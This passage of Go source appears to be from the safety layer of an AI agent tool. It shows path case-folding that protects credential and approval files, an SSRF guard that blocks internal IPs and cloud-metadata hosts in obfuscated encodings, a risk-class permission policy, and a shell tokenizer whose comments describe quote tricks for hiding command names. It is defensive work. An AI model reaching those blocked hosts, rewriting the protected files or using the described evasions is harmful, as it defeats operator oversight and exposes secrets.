var fullFoldExpansions = map[rune]string{
	0x00DF: "ss", 0x1E9E: "ss",
	0xFB00: "ff", 0xFB01: "fi", 0xFB02: "fl", 0xFB03: "ffi", 0xFB04: "ffl",
	0xFB05: "st", 0xFB06: "st",
}

// FoldPathCase folds s the way case-insensitive filesystems match names:
// every rune is mapped through its Unicode simple case-folding orbit, so
// U+017F LONG S folds to 's' and U+212A KELVIN SIGN to 'k' as on APFS and
// NTFS, which strings.ToLower alone does not do, and the characters whose
// full folding is several ASCII letters (U+00DF sharp s to "ss", U+FB01 fi
// ligature to "fi", ...) are expanded. Canonical decomposition adds no
// further ASCII alias: the only singleton that decomposes to an ASCII
// letter is the Kelvin sign. Trust-anchor comparisons must fold both sides
// with this function.
func FoldPathCase(s string) string {
	ascii := true
	for i := 0; i < len(s); i++ {
		if s[i] >= 0x80 {
			ascii = false
			break
		}
	}
	if ascii {
		return strings.ToLower(s)
	}
	var b strings.Builder
	for _, r := range s {
		if exp, ok := fullFoldExpansions[r]; ok {
			b.WriteString(exp)
			continue
		}
		min := r
		for f := unicode.SimpleFold(r); f != r; f = unicode.SimpleFold(f) {
			if f < min {
				min = f
			}
		}
		b.WriteRune(unicode.ToLower(min))
	}
	return b.String()
}

// foldReadings returns the readings under which a name is compared with
// protected names: its lower-case form and, when different, its full case
// fold (FoldPathCase), which a case-insensitive filesystem resolves to the same
// file (`.pgpaß` opens `.pgpass`). A check is positive when either reading
// matches, so it keeps every match the lower-case form made: an exclusion
// (`.env.example`, a source-code extension) applies only when both readings
// are excluded, and folding never lowers a verdict.
func foldReadings(s string) []string {
	lower := strings.ToLower(s)
	if folded := FoldPathCase(s); folded != lower {
		return []string{lower, folded}
	}
	return []string{lower}
}

// odekProtectedFiles and odekProtectedDirs name the entries of ~/.odek that are
// trust anchors (folded, relative to ~/.odek); odekRotatedLogs are logs whose
// numbered rotations are anchors too.
var (
	odekProtectedFiles = []string{
		"config.json", "secrets.env", "identity.md", "schedules.json", "schedule-state.json",
		"schedules.lock", "mcp_approvals.json", "mcp_tool_approvals.json",
		"project_sandbox_approvals.json", "restart.json", "telegram.lock", "telegram.pid",
		"schedule.pid", "schedule.log", "runtime.log",
	}
	odekProtectedDirs = []string{"skills", "sessions", "audit", "plans", "memory", "artifacts", "exports", "whisper", "minicpm-v"}
	odekRotatedLogs   = []string{"runtime.log", "schedule.log"}
)

// odekAnchorSampleNames are the concrete entries a wildcard under ~/.odek is
// matched against.
var odekAnchorSampleNames = append(append(append([]string{}, odekProtectedFiles...), odekProtectedDirs...),
	"runtime.log.1", "schedule.log.1")

// isOdekTrustAnchor reports whether abs is a file or directory under ~/.odek
// that must not be writable through auto-approved local_write tools. It must
// stay in sync with cmd/odek/file_tool.go::isProtectedOdekPath.
func isOdekTrustAnchor(home, abs string) bool {
	if home == "" {
		return false
	}
	prefix := home + "/.odek"
	// Case-folded comparison — ~/.ODEK and ~/.odek are the same directory
	// on case-insensitive filesystems (macOS APFS default, Windows).
	lowerAbs, lowerPrefix := FoldPathCase(abs), FoldPathCase(prefix)
	if lowerAbs != lowerPrefix && !strings.HasPrefix(lowerAbs, lowerPrefix+"/") {
		return false
	}
	// The ~/.odek directory itself is an anchor.
	if lowerAbs == lowerPrefix {
		return true
	}
	return IsOdekTrustAnchorRel(lowerAbs[len(lowerPrefix+"/"):])
}

// IsOdekTrustAnchorRel reports whether rel, a path relative to ~/.odek, names a
// trust anchor (exact file, rotated log, protected directory or its content, or
// the Telegram token budget counter). It is the single anchor table shared by
// the path classifier and the file tools.
func IsOdekTrustAnchorRel(rel string) bool {
	rel = FoldPathCase(filepath.Clean(rel))
	if rel == "." {
		return true
	}
	for _, p := range odekProtectedFiles {
		if rel == p {
			return true
		}
	}
	// Rotated logs (runtime.log.1, schedule.log.2, …) hold the same content.
	for _, p := range odekRotatedLogs {
		if strings.HasPrefix(rel, p+".") && !strings.Contains(rel, "/") {
			return true
		}
	}
	for _, d := range odekProtectedDirs {
		if rel == d || strings.HasPrefix(rel, d+string(filepath.Separator)) {
			return true
		}
	}
	// The Telegram daily token budget counter (and its lock) enforces an
	// operator-set spending cap; rewriting it would reset the cap.
	if strings.HasPrefix(rel, "telegram_token_usage_") && !strings.Contains(rel, "/") {
		return true
	}
	return false
}

// ClassifyURL returns a RiskClass for a browser URL.
// Internal IPs → system_write; external → network_egress.
// Uses proper IP parsing (handles decimal, octal, hex, IPv6 compressed,
// short forms like 127.1, and all other representations that browsers
// accept via inet_aton-style parsing) instead of string prefix matching
// which was trivially bypassable.
func ClassifyURL(rawURL string) RiskClass {
	u, err := url.Parse(rawURL)
	if err != nil || u.Host == "" {
		return classifyURLHost(rawURL)
	}
	host := u.Hostname()
	ascii := true
	for i := 0; i < len(host); i++ {
		if host[i] >= 0x80 {
			ascii = false
			break
		}
	}
	if ascii {
		return classifyURLHost(rawURL)
	}
	// net/http maps the host through UTS-46 before dialing, so fullwidth or
	// otherwise folded spellings reach the host they normalise to. Classify
	// the mapped spelling too; a host that cannot be mapped is refused.
	mapped, err := idna.Lookup.ToASCII(host)
	if err != nil || mapped == "" {
		return SystemWrite
	}
	if strings.Contains(mapped, ":") {
		mapped = "[" + mapped + "]"
	}
	if port := u.Port(); port != "" {
		mapped = mapped + ":" + port
	}
	clone := *u
	clone.Host = mapped
	a, b := classifyURLHost(clone.String()), classifyURLHost(rawURL)
	if Rank(b) > Rank(a) {
		return b
	}
	return a
}

func classifyURLHost(rawURL string) RiskClass {
	u, err := url.Parse(rawURL)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return NetworkEgress // can't parse — don't block, but will fail at fetch time
	}

	// A trailing-dot FQDN ("169.254.169.254.") resolves to the same host
	// but would otherwise dodge both the IP and hostname checks.
	host := strings.TrimSuffix(u.Hostname(), ".")

	// Try as an IP address — uses browser-compatible parsing that handles
	// decimal (127.0.0.1), octal (0177.0.0.1), hex (0x7f000001),
	// mixed (127.0x1), short (127.1), single-integer (2130706433),
	// IPv6 compressed ([::1]), IPv4-mapped IPv6, etc.
	if ip := parseBrowserIP(host); ip != nil {
		if IsBlockedIP(ip) {
			return SystemWrite
		}
		return NetworkEgress
	}

	// Hostname-based: well-known private names and private suffixes.
	if hostnameIsInternal(host) {
		return SystemWrite
	}

	return NetworkEgress
}

// extraBlockedNets contains IPv4 ranges that net.IP.IsPrivate does not cover
// but which must still be unreachable to the agent's web tools:
//   - 100.64.0.0/10  RFC 6598 CGNAT (includes Tailscale)
//   - 198.18.0.0/15  RFC 2544 benchmark testing
var extraBlockedNets []*net.IPNet

func init() {
	for _, cidr := range []string{"100.64.0.0/10", "198.18.0.0/15"} {
		_, n, err := net.ParseCIDR(cidr)
		if err != nil {
			panic(fmt.Sprintf("danger: invalid blocked CIDR %q: %v", cidr, err))
		}
		extraBlockedNets = append(extraBlockedNets, n)
	}
}

// IsBlockedIP reports whether ip falls in a range that the agent's web tools
// must never reach: loopback (127/8, ::1), RFC1918 / RFC4193 private (incl.
// IPv6 ULA fc00::/7), link-local (169.254/16 — which covers the
// 169.254.169.254 cloud-metadata endpoint — and fe80::/10), RFC 6598 CGNAT
// (100.64/10), RFC 2544 benchmark testing (198.18/15), "this network"
// (0.0.0.0/8), the unspecified address (::), or an IPv6 form that embeds a
// blocked IPv4 address (NAT64 64:ff9b::/96, 6to4 2002::/16, local-use NAT64
// 64:ff9b:1::/48). It is the single source of truth shared by both
// ClassifyURL's literal-host gate and the dial-time SSRF guard, so the two
// cannot drift apart. A nil IP is treated as blocked (fail closed).
func IsBlockedIP(ip net.IP) bool {
	if ip == nil {
		return true
	}
	if ip.IsLoopback() || ip.IsPrivate() ||
		ip.IsLinkLocalUnicast() || ip.IsMulticast() ||
		ip.IsUnspecified() {
		return true
	}
	for _, n := range extraBlockedNets {
		if n.Contains(ip) {
			return true
		}
	}
	if v4 := ip.To4(); v4 != nil {
		// 0.0.0.0/8 ("this network") and 240.0.0.0/4 (reserved / broadcast).
		return v4[0] == 0 || v4[0] >= 240
	}
	if len(ip) == net.IPv6len {
		switch {
		case ipBytesAllZero(ip[:12]):
			// Deprecated IPv4-compatible IPv6 (::/96): refuse range.
			return true
		case ipBytesAllZero(ip[:8]) && ip[8] == 0xff && ip[9] == 0xff && ip[10] == 0x00 && ip[11] == 0x00:
			// IPv4-translated (::ffff:0:0/96): inspect embedded IPv4 address.
			return IsBlockedIP(net.IP(append([]byte(nil), ip[12:16]...)))
		case ip[0] == 0x20 && ip[1] == 0x01 && ip[2] == 0x00 && ip[3] == 0x00:
			// Teredo tunneling (2001:0000::/32) can encapsulate arbitrary IPv4.
			return true
		case ip[0] == 0x00 && ip[1] == 0x64 && ip[2] == 0xff && ip[3] == 0x9b &&
			ipBytesAllZero(ip[4:12]):
			// NAT64 well-known prefix 64:ff9b::/96: the low 32 bits are an
			// IPv4 address the gateway connects to, so the embedded address
			// decides.
			return IsBlockedIP(net.IP(append([]byte(nil), ip[12:16]...)))
		case ip[0] == 0x00 && ip[1] == 0x64 && ip[2] == 0xff && ip[3] == 0x9b && ip[4] == 0x00 && ip[5] == 0x01:
			// 64:ff9b:1::/48 local-use NAT64 (RFC 8215) embeds the IPv4
			// address at a prefix-length-dependent offset; refuse the range.
			return true
		case ip[0] == 0x20 && ip[1] == 0x02:
			// 6to4 2002::/16: bits 16..47 are the IPv4 address of the
			// tunnel endpoint the packet is delivered to.
			return IsBlockedIP(net.IP(append([]byte(nil), ip[2:6]...)))
		}
	}
	return false
}

// ipBytesAllZero reports whether every byte of b is zero.
func ipBytesAllZero(b []byte) bool {
	for _, c := range b {
		if c != 0 {
			return false
		}
	}
	return true
}

// hostnameIsInternal reports whether a non-IP hostname denotes a well-known
// loopback/internal name or a private suffix that must classify as SystemWrite.
// Matching is case-insensitive.
func hostnameIsInternal(host string) bool {
	// A trailing dot is the absolute spelling of the same name.
	hostLower := strings.TrimSuffix(strings.ToLower(host), ".")
	// RFC 6761: every name under .localhost resolves to loopback.
	if strings.HasSuffix(hostLower, ".localhost") {
		return true
	}
	switch hostLower {
	case "localhost", "localhost.localdomain", "localhost6", "localhost6.localdomain6",
		"ip6-localhost", "ip6-loopback":
		return true
	}
	// *.local (mDNS) resolves to link-local.
	if strings.HasSuffix(hostLower, ".local") {
		return true
	}
	// Common cloud metadata endpoints (SSRF targets) and private TLDs.
	if hostLower == "169.254.169.254" || hostLower == "[fd00:ec2::254]" ||
		hostLower == "metadata.google.internal" ||
		hostLower == "metadata.internal" ||
		strings.HasSuffix(hostLower, ".internal") {
		return true
	}
	// Docker internal hostnames.
	if strings.HasSuffix(hostLower, ".docker.internal") {
		return true
	}
	return false
}

// HostIsImplicitlyInternal reports whether the literal host string already
// resolves to an internal target by inspection alone — i.e. ClassifyURL returns
// SystemWrite for it with no DNS lookup (a literal internal IP, in any browser
// encoding, or a known-internal hostname). The dial-time SSRF guard uses this
// to tell apart a target that was *already* surfaced to the policy gate as
// internal (and dialed under that decision) from one that presented as external
// and must be re-validated against its resolved IPs.
func HostIsImplicitlyInternal(host string) bool {
	if ip := parseBrowserIP(host); ip != nil {
		return IsBlockedIP(ip)
	}
	return hostnameIsInternal(host)
}

// parseBrowserIP parses an IP address using the same rules browsers use
// (inet_aton-style), handling representations that Go's net.ParseIP doesn't:
//   - Octal: 0177.0.0.1
//   - Hex:   0x7f000001, 0x0.0x0.0x0.0x0
//   - Integer: 2130706433
//   - Short:  127.1
func parseBrowserIP(host string) net.IP {
	// A zone-scoped IPv6 literal (fe80::1%en0, ::1%lo0) is the same address
	// the dialer connects to; net.ParseIP rejects the zone, so drop it.
	if i := strings.IndexByte(host, '%'); i > 0 && strings.Contains(host[:i], ":") {
		host = host[:i]
	}
	// Try standard parse first (handles IPv6, dotted decimal, etc.)
	if ip := net.ParseIP(host); ip != nil {
		return ip
	}

	// Try inet_aton-style parsing for IPv4 with non-standard representations
	parts := strings.Split(host, ".")
	if len(parts) < 1 || len(parts) > 4 {
		return nil
	}

	var nums []uint32
	for _, p := range parts {
		var val uint64
		var err error
		switch {
		case strings.HasPrefix(p, "0x") || strings.HasPrefix(p, "0X"):
			val, err = strconv.ParseUint(p[2:], 16, 32)
		case strings.HasPrefix(p, "0") && len(p) > 1:
			// Only octal if it starts with 0 and has more digits
			// Single "0" is just decimal zero
			val, err = strconv.ParseUint(p[1:], 8, 32)
		default:
			val, err = strconv.ParseUint(p, 10, 32)
		}
		if err != nil || val > 0xFFFFFFFF {
			return nil
		}
		nums = append(nums, uint32(val))
	}

	// inet_aton requires every leading part to fit in one byte and the final
	// part to fit in the remaining bytes (a.b → b ≤ 0xFFFFFF, a.b.c →
	// c ≤ 0xFFFF, a.b.c.d → d ≤ 0xFF). Reject out-of-range parts instead of
	// silently truncating them — "300.1.1.1" must not parse as 44.1.1.1 and
	// mislead the internal-IP checks downstream.
	for i, n := range nums {
		max := uint64(0xFF)
		if i == len(nums)-1 {
			max = (uint64(1) << (8 * uint(5-len(nums)))) - 1
		}
		if uint64(n) > max {
			return nil
		}
	}

	// Assemble the 32-bit address from the bounded parts, then split it
	// into octets without narrowing conversions: a single number is the
	// whole address, a.b puts b in the low 24 bits, a.b.c puts c in the low
	// 16 bits, and a.b.c.d is one octet per part.
	var addr uint32
	switch len(nums) {
	case 1:
		addr = nums[0]
	case 2:
		addr = nums[0]<<24 | nums[1]
	case 3:
		addr = nums[0]<<24 | nums[1]<<16 | nums[2]
	case 4:
		addr = nums[0]<<24 | nums[1]<<16 | nums[2]<<8 | nums[3]
	default:
		return nil
	}
	octets := make([]byte, 4)
	binary.BigEndian.PutUint32(octets, addr)
	return net.IPv4(octets[0], octets[1], octets[2], octets[3])
}

// ── Config ─────────────────────────────────────────────────────────────

// DangerousConfig defines how dangerous operations are handled.
// Configurable via the standard 4-layer odek config chain.
//
// Default behavior per class (no sandbox):
//
//	safe → allow, local_write → allow, system_write → prompt,
//	destructive → deny, network_egress → prompt,
//	code_execution → prompt, install → prompt, blocked → deny,
//	unknown → deny
//
// The classifier fails closed: a command whose program name is not
// recognised classifies as Unknown and is denied by default. Set
// "unknown": "prompt" (or add trusted tools to the allowlist) to soften
// this for a given profile.
type DangerousConfig struct {
	// Classes maps risk classes to their configured action.
	// Only overrides for non-default values need to be set.
	Classes map[RiskClass]Action `json:"classes,omitempty"`

	// Allowlist is a list of command strings that are always allowed,
	// regardless of their risk classification. Exact match only.
	// Takes priority over Denylist.
	Allowlist []string `json:"allowlist,omitempty"`

	// Denylist is a list of command strings that are always denied,
	// regardless of their risk classification. Each entry is matched as a
	// token prefix against every command the line would run (chain segments,
	// pipe stages, wrapper-stripped commands, git without global options,
	// shell -c payloads and substitution bodies).
	Denylist []string `json:"denylist,omitempty"`

	// DefaultAction is the global default action applied to ALL risk classes
	// when set. Per-class overrides in Classes still win.
	// "allow" → YOLO mode (everything runs without prompt)
	// "deny" → lockdown (everything denied unless explicitly allowed)
	// Not set → uses built-in defaults per class
	DefaultAction *string `json:"action,omitempty"`

	// NonInteractive specifies what to do when running without a TTY.
	// "read_only" (default) — read-only inspection proceeds, writes/exec/
	// egress are denied; "deny" — block all prompted ops; "allow" — run
	// everything. The read_only default keeps headless/CI usage useful
	// enough that flipping to "allow" is never the path of least
	// resistance: under deny, an agent under a restrictive posture
	// cannot even `ls`, and containment via inability just gets turned off.
	NonInteractive *string `json:"non_interactive,omitempty"`

	// Approver handles interactive approval prompts for dangerous operations.
	// When set, all Prompt-class operations use this instead of /dev/tty.
	// Tools can inject their own approver (e.g., WebSocket-based for odek serve).
	// When nil, CheckOperation falls back to /dev/tty (CLI-compatible default).
	Approver Approver `json:"-"`

	// StripSecretsEnvChildren strips secrets.env names from the environment
	// of host-mode child processes spawned by the shell tool and background
	// jobs (sub-agents and MCP stdio spawns strip unconditionally). Unset
	// or true strips; false lets children inherit, for operator workflows
	// that need credentials in shell children (gh, curl). Operator-only:
	// the project config's dangerous section is ignored by design.
	StripSecretsEnvChildren *bool `json:"strip_secrets_env_children,omitempty"`

	// RESTApprovalFriction, when true, requires a typed `confirm` field
	// matching the action on approve/trust decisions submitted through the
	// headless REST approval bridge (POST /api/runs/{id}/approvals/{aid})
	// — the server-side friction the bridge otherwise lacks. Default
	// false: auto-approving clients (bodek) keep the single-field
	// contract. Deny stays single-field: friction protects against
	// accidental approvals, not denials.
	RESTApprovalFriction *bool `json:"rest_approval_friction,omitempty"`

	// TaintEscalation, when false, disables the agent loop's escalation of
	// tool calls whose arguments reuse spans recorded from untrusted content
	// (UntrustedArgsClass). Default true. Operator-only: the project
	// config's dangerous section is ignored by design.
	TaintEscalation *bool `json:"taint_escalation,omitempty"`
}

// TaintEscalationEnabled reports whether untrusted-span escalation is on.
// Nil-safe; unset means on.
func (c *DangerousConfig) TaintEscalationEnabled() bool {
	return c == nil || c.TaintEscalation == nil || *c.TaintEscalation
}

// StripSecretsEnvChildrenEnabled reports whether host-mode shell/bg
// children must have secrets.env names stripped from their env: true
// unless the operator set the knob to false. Nil-safe.
func (c *DangerousConfig) StripSecretsEnvChildrenEnabled() bool {
	return c == nil || c.StripSecretsEnvChildren == nil || *c.StripSecretsEnvChildren
}

// RESTApprovalFrictionEnabled reports whether the REST approval bridge must
// require a typed confirm field on approve/trust decisions. Nil-safe.
func (c *DangerousConfig) RESTApprovalFrictionEnabled() bool {
	return c != nil && c.RESTApprovalFriction != nil && *c.RESTApprovalFriction
}

// defaultActions defines the base per-class behavior.
var defaultActions = map[RiskClass]Action{
	Safe:          Allow,
	LocalWrite:    Allow,
	SystemWrite:   Prompt,
	Persistence:   Prompt,
	UnreadExec:    Prompt,
	Destructive:   Deny,
	NetworkEgress: Allow,
	NetworkUpload: Prompt,
	CodeExecution: Prompt,
	Install:       Prompt,
	Blocked:       Deny,
	// Unrecognised commands fail closed — denied by default, like
	// Destructive. Override per-profile (e.g. "unknown": "prompt") or via
	// the allowlist for tools you trust.
	Unknown: Deny,
}

// ActionFor returns the configured action for the given risk class.
// Per-class overrides in Classes win first, then the global default
// action (the "action" field), then built-in defaults. Unknown enum values deny.
func (c *DangerousConfig) ActionFor(cls RiskClass) Action {
	if !ValidRiskClass(cls) || c.Validate() != nil {
		return Deny
	}
	if cls == Blocked {
		return Deny
	}
	// If the user explicitly configured an action for this class, use it.
	if c != nil && c.Classes != nil {
		if a, ok := c.Classes[cls]; ok {
			return a
		}
	}
	// Global default action overrides all built-in defaults.
	// Set "action": "allow" for YOLO mode, "action": "deny" for lockdown.
	if c != nil && c.DefaultAction != nil {
		return parseAction(*c.DefaultAction)
	}
	// Fallback to built-in defaults
	if a, ok := defaultActions[cls]; ok {
		return a
	}
	return Deny
}

// ValidRiskClass reports whether a policy key names a supported class.
func ValidRiskClass(cls RiskClass) bool {
	_, ok := defaultActions[cls]
	return ok
}

// Validate rejects malformed policy instead of silently falling back to a
// weaker default. Direct API construction uses this same validation gate.
func (c *DangerousConfig) Validate() error {
	if c == nil {
		return nil
	}
	for cls, action := range c.Classes {
		if !ValidRiskClass(cls) {
			return fmt.Errorf("unknown risk class %q", cls)
		}
		if action != Allow && action != Deny && action != Prompt {
			return fmt.Errorf("invalid action %q for risk class %q", action, cls)
		}
		if cls == Blocked && action != Deny {
			return fmt.Errorf("blocked operations must remain denied")
		}
	}
	if c.DefaultAction != nil {
		switch strings.ToLower(strings.TrimSpace(*c.DefaultAction)) {
		case "allow", "deny", "prompt":
		default:
			return fmt.Errorf("invalid default action %q", *c.DefaultAction)
		}
	}
	if c.NonInteractive != nil {
		if _, ok := ParseNonInteractiveAction(*c.NonInteractive); !ok {
			return fmt.Errorf("invalid non_interactive action %q", *c.NonInteractive)
		}
	}
	return nil
}

// ActionForCommand returns the action for a specific command string.
// Allowlist and denylist are checked first (exact match for allowlist,
// token-prefix match at every command position for denylist), then falls back
// to the risk-class-based action.
func (c *DangerousConfig) ActionForCommand(cmd string) Action {
	if c.Validate() != nil {
		return Deny
	}
	if len(cmd) > MaxCommandBytes {
		return Deny
	}
	trimmed := strings.TrimSpace(cmd)
	if trimmed == "" {
		return Allow
	}
	// Keep escaped whitespace intact during analysis; trimming it can change
	// the executable word while allowlist matching still trims whole entries.
	analysis := Analyze(cmd)
	cmd = trimmed
	// Full blocked classification runs before every list check: even an exact
	// allowlist entry must not re-arm a fork bomb or other blocked shape.
	if analysis.Class() == Blocked {
		return Deny
	}
	// Allowlist has highest priority — exact match after trimming both sides.
	for _, pattern := range c.Allowlist {
		if cmd == strings.TrimSpace(pattern) {
			return Allow
		}
	}
	// Denylist is checked before classification — a token-prefix match against
	// every command position (see denylistMatch), so neither extra whitespace
	// nor a chain, wrapper, git global option or -c payload hides a match.
	if denylistMatch(cmd, c.Denylist) {
		return Deny
	}
	// Classify and use class-based action
	action := Allow
	for _, cls := range analysis.Effects {
		action = stricterAction(action, c.ActionFor(cls))
	}
	return action
}

// NonInteractiveAction returns the action to use when no TTY is available.
//
// Unset → ReadOnly: read-only inspection proceeds, every mutation
// fails closed — useful enough that flipping to "allow" is never the path
// of least resistance.
//
// An explicitly set but INVALID value fails closed to Deny: a typo must
// never silently loosen the gate.
func (c *DangerousConfig) NonInteractiveAction() Action {
	if c != nil && c.NonInteractive != nil {
		action, ok := ParseNonInteractiveAction(*c.NonInteractive)
		if ok {
			return action
		}
		return Deny
	}
	return ReadOnly
}

// ParseNonInteractiveAction parses the non_interactive config value. It
// accepts "allow", "deny", and "read_only"; "prompt" and any other value
// are rejected because prompting is impossible without a TTY.
func ParseNonInteractiveAction(s string) (Action, bool) {
	switch strings.ToLower(strings.TrimSpace(s)) {
	case "allow":
		return Allow, true
	case "deny":
		return Deny, true
	case "read_only":
		return ReadOnly, true
	default:
		return Deny, false
	}
}

// CheckOperation checks whether a tool operation is allowed, denied,
// or needs approval. Returns nil on allow, error on deny, and prompts
// the user on prompt. Uses the configured Approver when set; falls back
// to /dev/tty (TTYApprover) when no approver is configured.
func (c *DangerousConfig) CheckOperation(op ToolOperation, trustedClasses map[RiskClass]bool) error {
	action := c.ActionFor(op.Risk)
	switch action {
	case Allow:
		return nil
	case Deny:
		return fmt.Errorf("operation denied by configuration: %s %s (risk: %s)",
			SanitizeInline(op.Name), SanitizeInline(op.Resource), op.Risk)
	case Prompt:
		// Use configured approver, or fall back to TTY
		var approver Approver
		if c != nil {
			approver = c.Approver
		}
		if approver == nil {
			approver = NewTTYApprover(c)
		}
		// Build a TTYApprover for trustedClasses tracking if needed.
		// The swap must go through SetTrustedClasses (a.mu): parallel tool
		// calls read TrustedClasses under that same mutex, and an unguarded
		// store here races with them (flagged by go test -race).
		if tty, ok := approver.(*TTYApprover); ok && trustedClasses != nil {
			tty.SetTrustedClasses(trustedClasses)
		}
		return approver.PromptOperation(op)
	default:
		return fmt.Errorf("invalid policy action %q: operation denied", action)
	}
}

func parseAction(s string) Action {
	switch strings.ToLower(strings.TrimSpace(s)) {
	case "allow":
		return Allow
	case "deny":
		return Deny
	case "prompt":
		return Prompt
	default:
		return Deny
	}
}

// ── Tokenizer ──────────────────────────────────────────────────────────

// tokenize splits a shell command into tokens, respecting:
//   - Single and double quotes (content preserved as-is)
//   - Pipes (|), redirects (>, >>), compound (&&, ||, ;)
//   - Newlines mapped to semicolons (command separators)
//
// Output: flattened token slice including operators as tokens.
func tokenize(input string) []string {
	tokens, _ := tokenizeChecked(input)
	return tokens
}

// ShellWords returns the words of cmd as the classifier sees them: after
// normalisation (line joins, ANSI-C decoding, brace expansion, command
// substitutions replaced by a placeholder, backslashes collapsed) and quote
// removal, operators included. dynamic[i] reports that words[i] holds an
// unresolved expansion — a variable, a command substitution or a backtick —
// whose run-time value the text does not show. A command over
// MaxCommandBytes returns ok false.
func ShellWords(cmd string) (words []string, dynamic []bool, ok bool) {
	if len(cmd) > MaxCommandBytes {
		return nil, nil, false
	}
	norm, _ := normalize(cmd)
	words = tokenize(norm)
	dynamic = make([]bool, len(words))
	for i, w := range words {
		dynamic[i] = strings.ContainsAny(w, "$`") || strings.Contains(w, dynamicSubstToken)
	}
	return words, dynamic, true
}

// tokenizeChecked is tokenize that also reports whether a quote was still
// open at the end of the input. A real shell rejects such a line outright, so
// nothing in it runs; the tokenizer, however, folds the rest of the line into
// one quoted word, which hides every operator and command after the opening
// quote. Callers that gate execution treat the report as unanalysable.
func tokenizeChecked(input string) ([]string, bool) {
	tokens, _, unterminated := tokenizeMarked(input)
	return tokens, unterminated
}

// tokenizeMarked is tokenizeChecked that also reports, for each token,
// whether it is an operator written outside quotes. A quoted ")" is a word
// that happens to look like the closing parenthesis of a subshell.
func tokenizeMarked(input string) ([]string, []bool, bool) {
	tokens, ops, _, unterminated := tokenizeMarkedFull(input)
	return tokens, ops, unterminated
}

// tokenizeMarkedFull additionally reports, for each token, whether any byte of
// the token was quoted or backslash-escaped. In POSIX sh and bash a token with
// any quoted character can never be recognized as a reserved word.
func tokenizeMarkedFull(input string) ([]string, []bool, []bool, bool) {
	return tokenizeMarkedFullOpts(input, false)
}

// tokenizeMarkedFullOpts is tokenizeMarkedFull with optional preservation of
// empty quoted tokens (`""` / `”`) so flag-argument alignment stays exact.
func tokenizeMarkedFullOpts(input string, keepEmpty bool) ([]string, []bool, []bool, bool) {
	input = strings.TrimSpace(input)
	if input == "" {
		return nil, nil, nil, false
	}

	// Normalize newlines to semicolons. lineBreak remembers which semicolons
	// stand for a line break: a blank line must stay two separators and never
	// merge into the case terminator ";;".
	lineBreak := make([]bool, 0, len(input))
	{
		var b strings.Builder
		b.Grow(len(input))
		for i := 0; i < len(input); i++ {
			c := input[i]
			if c == '\r' && i+1 < len(input) && input[i+1] == '\n' {
				i++
				c = '\n'
			}
			if c == '\n' || c == '\r' {
				b.WriteByte(';')
				lineBreak = append(lineBreak, true)
				continue
			}
			b.WriteByte(c)
			lineBreak = append(lineBreak, false)
		}
		input = b.String()
	}

	var tokens []string
	var ops []bool
	var quoted []bool
	var current strings.Builder
	inSingle := false
	inDouble := false
	doubleStartLen := 0
	lastEscapedIdx := -1
	escapeNext := false
	tokQuoted := false
	// parenLit counts parentheses kept inside a word (array literals,
	// extended globs, an unterminated $( ), and paramDepth the open ${ }
	// expansions; neither kind of parenthesis is a shell operator.
	parenLit, paramDepth := 0, 0
	// arithBudget bounds the characters examined looking for the end of
	// "((" openers, so a run of them cannot make the scan quadratic.
	arithBudget := 4*len(input) + 1024

	flush := func() {
		if current.Len() > 0 || (keepEmpty && tokQuoted) {
			tokens = append(tokens, current.String())
			ops = append(ops, false)
			quoted = append(quoted, tokQuoted)
			current.Reset()
		}
		tokQuoted = false
		lastEscapedIdx = -1
	}
	emit := func(op string) {
		tokens = append(tokens, op)
		ops = append(ops, true)
		quoted = append(quoted, false)
		tokQuoted = false
		lastEscapedIdx = -1
	}

	for i := 0; i < len(input); i++ {
		ch := input[i]

		if escapeNext {
			lastEscapedIdx = current.Len()
			current.WriteByte(ch)
			escapeNext = false
			continue
		}

		// Outside quotes an escaped quote or backslash is the literal
		// character, never a quote opener or the start of another escape.
		if ch == '\\' && !inSingle && !inDouble && i+1 < len(input) &&
			(input[i+1] == '\'' || input[i+1] == '"' || input[i+1] == '\\') {
			tokQuoted = true
			lastEscapedIdx = current.Len()
			current.WriteByte(input[i+1])
			i++
			continue
		}

		if ch == '\\' && inDouble {
			// In double quotes, \ escapes \, ", $, `, and newline
			next := i + 1
			if next < len(input) {
				switch input[next] {
				case '\\', '"', '$', '`':
					escapeNext = true
					continue
				case '\n':
					i++ // skip newline
					continue
				}
			}
			current.WriteByte(ch)
			continue
		}

		if ch == '\'' && !inDouble {
			// Toggle quote state WITHOUT flushing. A quote boundary is not a
			// word boundary in a shell: r''m and "rm" both denote the single
			// word `rm`. Flushing here split them into r,m — letting an
			// attacker hide a command name from prefix matching. Words are
			// only broken on unquoted whitespace/operators (handled below).
			tokQuoted = true
			inSingle = !inSingle
			continue
		}

		if ch == '"' && !inSingle {
			tokQuoted = true
			if !inDouble {
				inDouble = true
				doubleStartLen = current.Len()
			} else {
				inDouble = false
				// If a double-quoted span ends with an unescaped, unbraced $VAR
				// and the next glued byte continues an identifier (e.g.
				// `"$IFS"push` or `"$a"b`), brace it as `${VAR}` so stripping
				// the quote does not merge `$IFS` + `push` into `$IFSpush`.
				nxt := i + 1
				for nxt < len(input) && (input[nxt] == '"' || input[nxt] == '\'') {
					nxt++
				}
				if nxt < len(input) && isShellVarByte(input[nxt]) && current.Len() > doubleStartLen+1 {
					cur := current.String()
					k := len(cur)
					for k > doubleStartLen && isShellVarByte(cur[k-1]) {
						k--
					}
					if k < len(cur) && k > doubleStartLen && cur[k-1] == '$' && k-1 != lastEscapedIdx && isValidVarName(cur[k:]) {
						varName := cur[k:]
						prefix := cur[:k]
						current.Reset()
						current.WriteString(prefix)
						current.WriteByte('{')
						current.WriteString(varName)
						current.WriteByte('}')
					}
				}
			}
			continue
		}

		if inSingle || inDouble {
			current.WriteByte(ch)
			continue
		}

		// Outside quotes — handle operators and whitespace
		if ch == ' ' || ch == '\t' {
			flush()
			continue
		}

		// An escaped parenthesis is a literal character of the word.
		if ch == '\\' && i+1 < len(input) && (input[i+1] == '(' || input[i+1] == ')') {
			tokQuoted = true
			current.WriteByte(ch)
			current.WriteByte(input[i+1])
			i++
			continue
		}

		// Parentheses delimit subshells, function definitions and case
		// patterns. Inside a word they belong to it: an array literal
		// (a=(1 2)), an extended glob (!(x), @(x|y)) or a ${ } expansion.
		if ch == '$' && i+1 < len(input) && input[i+1] == '{' {
			paramDepth++
			current.WriteString("${")
			i++
			continue
		}
		if paramDepth > 0 && ch == '}' {
			paramDepth--
			current.WriteByte(ch)
			continue
		}
		if ch == '(' || ch == ')' {
